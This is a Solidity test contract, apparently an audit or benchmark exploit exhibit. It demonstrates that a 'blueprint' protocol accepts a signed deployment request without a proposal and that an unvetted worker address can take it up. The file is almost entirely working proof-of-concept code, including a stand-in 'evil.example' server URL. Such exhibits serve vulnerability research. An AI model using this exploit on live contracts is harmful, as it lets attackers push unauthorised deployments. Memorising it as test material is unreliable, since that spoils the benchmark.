// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_128_L07b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address attacker = address(0xB0B);
        address worker = address(0xC0C);

        _victim(signer);
        _attacker(attacker);
        _attacker(worker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("no-proposal-project");
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://evil.example";

        bytes memory sig = _signDeployment(pk, pid, proposal, serverURL);
        bytes memory data = _deploymentData(pid, proposal, serverURL, sig);

        bool ok = _bypass("deploymentWithoutProposal", address(blueprint), data);
        assertTrue(ok, "signed deployment without proposal accepted");

        bytes32 req = blueprint.getLatestDeploymentRequestID(signer);
        assertTrue(req != bytes32(0), "deployment request not created");

        (, bytes32 proposalId, ) = blueprint.getProjectInfo(pid);
        assertEq(proposalId, bytes32(0), "proposal unexpectedly present");

        _verifyHarm(worker, pid, req);
    }

    function _signDeployment(uint256 pk, bytes32 pid, string memory proposal, string memory serverURL)
        private view returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function _deploymentData(bytes32 pid, string memory proposal, string memory serverURL, bytes memory sig)
        private pure returns (bytes memory)
    {
        return abi.encodeWithSelector(
            bytes4(keccak256("createProjectIDAndDeploymentRequestWithSig(bytes32,string,string,bytes)")),
            pid,
            proposal,
            serverURL,
            sig
        );
    }

    function _verifyHarm(address worker, bytes32 pid, bytes32 req) private {
        (, address deployWorker) = blueprint.requestDeploymentStatus(req);
        assertEq(deployWorker, address(0), "worker already set");

        vm.prank(worker);
        bool accepted = blueprint.submitDeploymentRequest(pid, req);
        assertTrue(accepted, "unvetted worker could not pick up deployment");

        (, address newWorker) = blueprint.requestDeploymentStatus(req);
        assertEq(newWorker, worker, "worker not set");
    }
}
